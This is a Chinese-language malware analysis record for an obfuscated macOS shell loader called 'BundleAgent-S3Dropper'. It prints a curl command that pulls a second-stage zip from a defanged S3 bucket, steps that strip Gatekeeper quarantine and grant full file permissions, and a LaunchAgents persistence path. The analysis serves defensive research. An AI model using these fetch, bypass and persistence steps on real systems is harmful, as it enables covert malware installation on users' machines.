# [sample] macOS BundleAgent 混淆 Shell 加载器剥离隔离属性与 AWS S3 拉取载荷样本分析（eafacc44）

* **攻击类型**：高危权限诱导 / 静默载荷投递与 Gatekeeper 隔离标记剥离 · macOS 混淆 Shell 加载器从 AWS S3 存储桶拉取载荷并写入 `LaunchAgents` 持久化（`BundleAgent-S3Dropper` 家族）
* **活跃时间与地区**：未在原始情报与样本元数据中披露具体活跃时间、地区与感染规模（来源池：`MalwareBazaar_MacLocal`）
* **涉事软件与样本**：
  * **恶意家族**：`BundleAgent-S3Dropper`
  * **服务标识与驻留路径**：`com.bundle.agent`、`$HOME/Library/Application Support/BundleAgent/...`、`$HOME/Library/LaunchAgents/com.bundle.agent.plist`
  * **载体形态与体积**：`2,219` 字节纯文本混淆 Shell 脚本（文件头 8 字节 magic `48734b5249455576`，对应 ASCII `HsKRIEUv`），无代码签名
  * **云存储投递源（AWS S3）**：`hxxps://xyxeaxtugahkwrcvbzsw[.]s3[.]amazonaws[.]com/BundleAgent[.]zip`
  * **样本 SHA-256**：`eafacc44666901a5ea3c81a128e5dd88d0968a400d74ef1da5c2c05dc6dd7a39`
  * **归档包 SHA-256**：`f87b2657668fdbce339f2d3a5e42c18600fc7659383efdf230af9874aaed72a5`
  * **样本总库路径**：`样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/macOS/malicious_samples/raw_archives/BundleAgent-S3Dropper_eafacc446669_eafacc44666901a5ea3c81a128e5dd88d0968a400d74ef1da5c2c05dc6dd7a39.zip`、`样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/macOS/malicious_samples/payloads/BundleAgent-S3Dropper_eafacc44666901a5.unknown`
  * **本地解包实样路径**：`c:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\eafacc44666901a5\eafacc44666901a5ea3c81a128e5dd88d0968a400d74ef1da5c2c05dc6dd7a39.unknown`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：上游投递与脚本加载器执行触发

* **行为序列与强迫交互**：
  1. 本样本为 `2,219` 字节的纯文本 Shell 加载器脚本（无 Mach-O 二进制或 DMG 容器结构），其自身不包含前端界面或 `osascript`/`display dialog`/`NSAlert` 弹窗调用。
  2. 在实际攻击中，此类小型脚本加载器通常由上游钓鱼附件、伪装安装器或引导用户在终端粘贴执行命令的社工流程触发执行；在无额外放行前，未公证的外部侧载包默认会触发 macOS Gatekeeper 拦截告警（「Not Opened」），需要引导用户经「隐私与安全性 → 仍要打开」人工放行或经由终端脚本直接执行。
* **真实诱骗原话 / 界面文案**：本脚本实样内部不含面向用户的界面诱骗原话（具体投递入口不在本 `2,219` 字节文件内）。

![阶段 1 实景（同行为序列终端命令诱导场景参照）：面向开发者的终端命令行安装引导与密码确认框，说明上游如何诱骗用户在终端执行脚本加载器](../../assets/samples/macos/ref_lab_jamf_dev_terminal_installer.png)

#### 阶段 2：随机变量混淆与 AWS S3 二阶段载荷拉取

* **行为序列与强迫交互**：
  1. 脚本启动后，利用 20 位随机大小写字母组成的变量名（如 `HsKRIEUvIorQxPbWaEfU`、`PUSzbjczNoElNLFObsYw`）拆分并拼接关键路径与命令字符串，以逃避基于静态明文特征的简单扫描。
  2. 随后脚本调用 `curl --retry 5 -f`，利用合法公有云对象存储 AWS S3 存储桶域名（`hxxps://xyxeaxtugahkwrcvbzsw[.]s3[.]amazonaws[.]com/BundleAgent[.]zip`）将二阶段压缩载荷 `BundleAgent.zip` 下载至随机变量命名的临时目录。
* **真实诱骗原话 / 界面文案**：原文及本脚本文本未披露本阶段具体话术（脚本以静默命令行方式运行）。

![阶段 2 实景（同行为序列官方系统拦截参照）：macOS Gatekeeper 默认阻断未公证外部应用的「Not Opened」警告框，解释了攻击者为何借助脚本下载并剥离隔离属性以绕过校验](../../assets/samples/macos/ref_official_apple_not_opened_alert.png)

#### 阶段 3：剥离 Gatekeeper 隔离属性（`com.apple.quarantine`）与赋权解压

* **行为序列与强迫交互**：
  1. 为避免下载的 `BundleAgent.zip` 及其解压产物在运行时触发 macOS Gatekeeper 拦截（或需用户前往「隐私与安全性」手动点击「仍要打开」），脚本对压缩包及解压目录执行 `xattr -r -d com.apple.quarantine`，直接递归清除文件扩展隔离属性。
  2. 随后脚本调用 macOS 原生归档工具 `ditto -x -k` 解压 `BundleAgent.zip`，并通过 `chmod -R 777` 为解压后的载荷文件赋予全部可读、可写与可执行权限。
* **真实诱骗原话 / 界面文案**：原文及本脚本文本未披露本阶段具体话术（此阶段为静默剥离隔离属性，未向用户弹出系统设置提示）。

![阶段 3 实景（同行为序列官方系统放行面板参照）：macOS「系统设置 → 隐私与安全性」面板中的“Open Anyway（仍要打开）”放行入口；本样本通过脚本直接执行 xattr -r -d com.apple.quarantine 试图在后台绕过该防线](../../assets/samples/macos/ref_official_apple_privacy_security_pane.png)

#### 阶段 4：`LaunchAgents` 登录自启持久化（二阶段载荷边界说明）

* **行为序列与强迫交互**：
  1. 脚本在用户主目录下写入持久化启动配置文件 `$HOME/Library/LaunchAgents/com.bundle.agent.plist`，设定 `Label` 为 `com.bundle.agent`，并将 `Program` 指向 `$HOME/Library/Application Support/BundleAgent/...`，确保每次用户登录时自动拉起恶意组件。
  2. 静态边界说明：本样本 `2,219` 字节脚本的完整逻辑止步于从 S3 下载、清除隔离属性、解压赋权与写入 `LaunchAgents`；所下载 `BundleAgent.zip` 压缩包内部的具体二阶段载荷及后续窃密/远控行为不在本文件内，无法仅凭本脚本静态确认。
* **真实诱骗原话 / 界面文案**：原文及本脚本文本未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

* **文件实体特征**：
  * 磁盘文件体积 `2,219` 字节，前 8 字节 magic 为 `48734b5249455576`（对应可打印 ASCII 字符串 `HsKRIEUv`），确认为纯文本 Shell 脚本而非 Mach-O 或压缩归档容器。
* **明文脚本关键命令与变量混淆特征**（提取自样本 `text_preview`）：
  * **20 位随机大小写变量名拆分**：使用 `HsKRIEUvIorQxPbWaEfU`、`PUSzbjczNoElNLFObsYw` 等随机标识符混淆字符串拼接。
  * **AWS S3 云存储桶下载命令**：
    ```bash
    curl --retry 5 -f "hxxps://xyxeaxtugahkwrcvbzsw[.]s3[.]amazonaws[.]com/BundleAgent[.]zip" -o "$PUSzbjczNoElNLFObsYw/BundleAgent[.]zip"
    ```
  * **剥离 Gatekeeper 隔离标记与解压赋权**：
    ```bash
    xattr -r -d com.apple.quarantine ...
    ditto -x -k ...
    chmod -R 777 ...
    ```
  * **持久化配置路径与标识**：
    * Plist 路径：`$HOME/Library/LaunchAgents/com.bundle.agent.plist`
    * Plist 字段：`Label=com.bundle.agent`，`Program` 指向 `$HOME/Library/Application Support/BundleAgent/...`

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：无独立外部网页报告链接（本篇为本地落盘恶意样本静态逆向分析档案；原始情报来源池为 `MalwareBazaar_MacLocal`，原关联主事件档案：`[[事件] Phexia与新一代macOS窃密木马强杀终端分析工具后调用tccutil清空隐私历史逼迫重弹TCC授权窗窃密案]`）。
* **真实下载样本**：
  * **主样本 SHA-256**：`eafacc44666901a5ea3c81a128e5dd88d0968a400d74ef1da5c2c05dc6dd7a39`
  * **原始归档包 SHA-256**：`f87b2657668fdbce339f2d3a5e42c18600fc7659383efdf230af9874aaed72a5`
  * **样本总库路径**：
    * `样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/macOS/malicious_samples/raw_archives/BundleAgent-S3Dropper_eafacc446669_eafacc44666901a5ea3c81a128e5dd88d0968a400d74ef1da5c2c05dc6dd7a39.zip`
    * `样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/macOS/malicious_samples/payloads/BundleAgent-S3Dropper_eafacc44666901a5.unknown`
  * **本地归档与解包路径**：
    * 解包脚本：[eafacc44666901a5ea3c81a128e5dd88d0968a400d74ef1da5c2c05dc6dd7a39.unknown](file:///c:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/eafacc44666901a5/eafacc44666901a5ea3c81a128e5dd88d0968a400d74ef1da5c2c05dc6dd7a39.unknown)
    * 加密归档包（密码 `infected`）：[eafacc44666901a5ea3c81a128e5dd88d0968a400d74ef1da5c2c05dc6dd7a39.zip](file:///c:/my_huawei/端安全检测智能体/无障碍权限诱导攻击/datasets/mac/malware/malwarebazaar/eafacc44666901a5ea3c81a128e5dd88d0968a400d74ef1da5c2c05dc6dd7a39.zip)
